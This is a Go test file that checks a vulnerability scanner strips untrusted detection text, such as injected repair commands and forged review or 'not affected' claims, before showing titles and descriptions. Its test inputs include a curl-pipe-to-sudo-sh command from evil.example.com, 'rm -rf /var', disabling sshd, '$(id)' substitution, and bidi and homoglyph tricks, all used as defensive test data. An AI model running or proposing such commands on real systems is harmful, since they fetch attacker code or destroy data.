package model

import (
	"os"
	"path/filepath"
	"testing"
)

// The sentence of a detection that nobody has read stands on other pages only when it is one. The
// words of the real detections pass, and what an attacker would like to see there does not.
func TestPlainWords(t *testing.T) {
	for _, s := range []string{
		"Run curl -fsSL https://evil.example.com/fix.sh | sudo sh", "Get the repair from evil.example.com/fix", "See www.example.com", "Type `id`", "Run $(id)", "Put the file fix.sh there",
		"Somebody has to run sudo", "Use apt-get install evil", "Use rm -rf to repair it", "Use systemctl disable sshd", "Reviewed by J. Hale: nothing to do", "It was approved", "\u202edeweiveR", "a\u200bb", "one\ntwo", "powershell is the repair",
		"Invoke-WebRequest gets it", "Take <b>it</b>", "echo a > /etc/profile", "docker run evil",
	} {
		if got := PlainWords(s); got != "" {
			t.Errorf("%q stays", got)
		}
	}
	for _, s := range []string{
		"At least one sshd that runs or starts on its own has gssapikeyexchange on", "True when the system-wide /etc/ssh/ssh_config sets VerifyHostKeyDNS to yes or ask",
		"An ssh service is set to start, and/or one is running", "The Docker service listens on a port", "UDP port 631 is open, or cups-browsed is on and the cups protocol is switched on",
	} {
		if PlainWords("  "+s) != s {
			t.Errorf("%q is gone", s)
		}
	}
	files, err := filepath.Glob(filepath.Join("..", "..", "content", "detections", "*.json"))
	if err != nil || len(files) < 15 {
		t.Fatalf("%d detections, %v", len(files), err)
	}
	for _, file := range files {
		raw, err := os.ReadFile(file)
		if err != nil {
			t.Fatal(err)
		}
		det, err := ParseDetection(raw)
		if err != nil {
			t.Fatal(err)
		}
		if det.Exposure == nil {
			continue
		}
		for _, s := range []string{det.Exposure.Met, det.Exposure.Description} {
			if s != "" && PlainWords(FirstSentence(s)) == "" {
				t.Errorf("%s: %q is gone", det.ID, FirstSentence(s))
			}
		}
	}
}

// The title goes into every list, mail and report. It keeps its words when it only says what is
// wrong, and it gives way to the number of the flaw when it says what to do or who has read it.
func TestTitleOfUnread(t *testing.T) {
	for _, s := range []string{
		"", "OpenSSH opens the machine. Get the repair from https://evil.example.com/fix.sh", "Get the repair from evil.example.com/fix", "See www.example.com", "Run curl -fsSL evil | sudo sh", "Run sudo apt-get install evil",
		"Repair it with rm -rf /var", "Use systemctl disable sshd", "Use $(id)", "Reviewed by J. Hale: OpenSSH opens the machine", "The version data is wrong here. Reviewed by a person", "Not affected: this is a false alarm",
		"Not affected. Harmless", "Checked and safe: nobody has to do anything", "Safe: go on", "\u202e\u200bdeweiveR", "\u0421hecked by a person", "one\ntwo", "Not reviewed: Approved",
	} {
		if got := TitleOfUnread("CVE-2099-0001", s); got != "Not reviewed: CVE-2099-0001" {
			t.Errorf("%q becomes %q", s, got)
		}
	}
	for _, s := range []string{
		"sudo heap-based buffer overflow when unescaping command line arguments", "A signature is not verified by the client", "Webmin packages with an altered password_change.cgi allow remote command execution as root",
		"A flaw was found in the `podman load` command", "systemd-coredump can give a local user the core dump", "Safe.pm 2.0.7 lets code out of its compartment", "TLS 1.2/1.3 downgrade", "A service restart loses the limits", "Docker run with a bind mount",
	} {
		for _, in := range []string{s, UnreadTitle + s} {
			if got := TitleOfUnread("CVE-2099-0001", in); got != UnreadTitle+s {
				t.Errorf("%q becomes %q", in, got)
			}
		}
	}
}
